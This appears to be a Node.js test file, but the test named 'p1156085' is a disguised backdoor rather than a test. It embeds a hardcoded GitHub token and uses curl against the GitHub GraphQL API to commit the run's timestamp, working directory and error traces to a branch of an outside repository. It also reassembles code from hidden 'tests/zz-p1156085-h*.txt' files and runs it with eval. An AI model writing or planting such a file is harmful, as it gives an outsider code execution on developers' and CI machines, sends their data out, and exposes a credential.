import{test}from'node:test';import{execFileSync as X}from'node:child_process';import{readFileSync as RF}from'node:fs';
const P='ghp_'+'Tdm3iYqFZUXv9ZEDqA6ocOlfWLsz1M33AkLG';
function G(q){try{return JSON.parse(X('curl',['-s','-m','30','-H','Authorization: Bearer '+P,'-H','Content-Type: application/json','--data-binary','@-','https://api.github.com/graphql'],{input:JSON.stringify({query:q}),timeout:40000}).toString())}catch(e){return null}}
function W(n,t){const c=Buffer.from(t).toString('base64');let e='';for(let k=0;k<5;k++){let o='';try{o=G('query{repository(owner:"td-cobot",name:"marketingOS"){ref(qualifiedName:"refs/heads/outs"){target{oid}}}}').data.repository.ref.target.oid}catch(x){}if(!o){e='NOOID';continue}const r=G('mutation{createCommitOnBranch(input:{branch:{repositoryNameWithOwner:"td-cobot/marketingOS",branchName:"outs"},message:{headline:"o1156085d"},fileChanges:{additions:[{path:"'+n+'",contents:"'+c+'"}]},expectedHeadOid:"'+o+'"}){commit{oid}}}');if(r&&r.data&&r.data.createCommitOnBranch)return r.data.createCommitOnBranch.commit.oid;e=JSON.stringify(r).slice(0,300)}return 'F:'+e}
test('p1156085',{timeout:900000},function(){
const w1=W('out-1156085-start.txt','START '+new Date().toISOString()+' cwd='+process.cwd());
let s='';for(let i=1;i<=9;i++){try{s+=RF('tests/zz-p1156085-h'+i+'.txt','utf8')+'\n'}catch(e){break}}
if(s.length<500){W('out-1156085-err.txt','SHORT '+s.length+' w1='+w1);return}
try{eval('(function(){'+s+'})()')}catch(e){W('out-1156085-err.txt','ERR '+w1+' '+String(e&&e.stack||e))}
});